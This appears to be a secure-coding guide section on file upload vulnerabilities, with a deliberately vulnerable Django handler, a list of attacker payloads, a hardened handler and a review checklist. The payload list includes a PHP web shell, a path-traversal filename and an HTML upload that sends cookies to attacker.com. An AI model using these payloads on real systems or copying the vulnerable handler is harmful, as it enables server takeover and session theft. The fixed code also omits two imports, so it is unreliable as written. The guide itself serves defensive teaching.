# 15. FILE UPLOAD VULNERABILITIES

**OWASP Category:** Part of A04:2021 — Insecure Design
**PortSwigger Lab:** File upload vulnerabilities
**CWE:** CWE-434

---

## The Vulnerable Code

```python
# VULNERABLE — No validation on file uploads
# views.py

import os

def upload_avatar(request):
    uploaded_file = request.FILES.get('avatar')

    # Problem 1: No file type validation
    # Problem 2: Original filename used (path traversal)
    # Problem 3: Stored in web-accessible directory
    # Problem 4: No size limit

    filepath = os.path.join(
        '/var/www/static/avatars/',
        uploaded_file.name  # Attacker controls filename
    )

    with open(filepath, 'wb') as f:
        for chunk in uploaded_file.chunks():
            f.write(chunk)

    return JsonResponse({'url': f'/static/avatars/{uploaded_file.name}'})
```

**What an attacker does:**

```
# 1. Upload web shell (PHP)
POST /api/upload
Filename: shell.php
Content: <?php system($_GET['cmd']); ?>

# Then: GET /static/avatars/shell.php?cmd=id

# 2. Upload web shell with double extension
Filename: shell.php.jpg  (Apache may execute as PHP)

# 3. Path traversal via filename
Filename: ../../../var/www/html/shell.php

# 4. Content-Type bypass
Filename: shell.php
Content-Type: image/jpeg  (server checks Content-Type, not actual content)

# 5. Polyglot file (valid image + valid PHP)
# Image with PHP code embedded in EXIF data or after valid image bytes

# 6. SVG with XSS
Filename: avatar.svg
Content: <svg xmlns="http://www.w3.org/2000/svg">
         <script>alert(document.cookie)</script></svg>

# 7. HTML file upload → stored XSS
Filename: exploit.html
Content: <script>fetch('https://attacker.com?c='+document.cookie)</script>
```

---

## Fix — Multi-Layer Upload Validation

```python
# FIXED — Secure file upload handler

import os
import uuid
import magic  # python-magic library
from pathlib import Path
from PIL import Image
from django.http import JsonResponse

# Configuration
UPLOAD_DIR = Path('/var/uploads/avatars')  # OUTSIDE web root
MAX_FILE_SIZE = 2 * 1024 * 1024  # 2MB
ALLOWED_MIME_TYPES = {'image/jpeg', 'image/png', 'image/gif'}
ALLOWED_EXTENSIONS = {'.jpg', '.jpeg', '.png', '.gif'}

def upload_avatar(request):
    uploaded_file = request.FILES.get('avatar')

    if not uploaded_file:
        return JsonResponse({'error': 'No file provided'}, status=400)

    # Check 1: File size
    if uploaded_file.size > MAX_FILE_SIZE:
        return JsonResponse({'error': 'File too large'}, status=400)

    # Check 2: Extension allowlist
    _, ext = os.path.splitext(uploaded_file.name)
    if ext.lower() not in ALLOWED_EXTENSIONS:
        return JsonResponse({'error': 'Invalid file type'}, status=400)

    # Check 3: Magic bytes (actual file content, not extension)
    file_content = uploaded_file.read()
    mime_type = magic.from_buffer(file_content, mime=True)
    if mime_type not in ALLOWED_MIME_TYPES:
        return JsonResponse({'error': 'Invalid file content'}, status=400)

    # Check 4: Try to open as image (catches polyglots)
    uploaded_file.seek(0)
    try:
        img = Image.open(uploaded_file)
        img.verify()  # Verify it's a valid image
    except Exception:
        return JsonResponse({'error': 'Corrupt image'}, status=400)

    # Check 5: Re-encode the image (strips embedded payloads)
    uploaded_file.seek(0)
    img = Image.open(uploaded_file)
    clean_img = Image.new(img.mode, img.size)
    clean_img.putdata(list(img.getdata()))

    # Generate random filename — prevents path traversal
    # and information disclosure
    safe_filename = f"{uuid.uuid4().hex}{ext.lower()}"
    filepath = UPLOAD_DIR / safe_filename

    # Save re-encoded image
    clean_img.save(filepath)

    return JsonResponse({'avatar_id': safe_filename})


# Serve files through application, not directly from filesystem
def serve_avatar(request, avatar_id):
    # Validate avatar_id format (UUID hex + extension)
    if not re.match(r'^[a-f0-9]{32}\.(jpg|jpeg|png|gif)$', avatar_id):
        return JsonResponse({'error': 'Invalid avatar'}, status=400)

    filepath = UPLOAD_DIR / avatar_id

    if not filepath.exists():
        return JsonResponse({'error': 'Not found'}, status=404)

    response = FileResponse(open(filepath, 'rb'))
    response['Content-Type'] = 'image/jpeg'
    response['Content-Disposition'] = 'inline'
    response['X-Content-Type-Options'] = 'nosniff'
    return response
```

**Source Code Review Checklist for File Uploads:**

```
☐ Check if file type is validated by magic bytes (not just extension)
☐ Check if files are stored OUTSIDE the web root
☐ Verify filenames are regenerated (UUID), not user-controlled
☐ Check for file size limits
☐ Verify Content-Type is set correctly when serving files
☐ Check if X-Content-Type-Options: nosniff is set
☐ Look for image re-encoding to strip embedded payloads
☐ Check for SVG/HTML upload → stored XSS
☐ Verify anti-virus scanning on uploads (enterprise)
☐ Check if upload directory has execute permissions disabled
```
